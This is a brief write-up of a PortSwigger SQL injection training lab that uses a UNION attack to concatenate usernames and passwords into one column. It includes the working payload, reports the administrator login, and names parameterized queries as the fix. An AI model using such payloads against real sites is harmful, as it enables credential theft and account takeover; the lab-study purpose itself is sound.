    # PortSwigger SQLi Lab 06 — Multiple Values in Single Column

- **Lab:** SQL injection UNION attack, retrieving multiple values in a single column
- **Column setup:** 2 columns, only column 2 accepts text
- **Payload:** `'+UNION+SELECT+NULL,username||'~'||password+FROM+users--`
- **Why `||` works:** Concatenates username and password into one text string using `~` as a separator.
- **Result:** Extracted `administrator~<password>` and logged in as administrator.
- **Fix:** Parameterized queries / prepared statements.
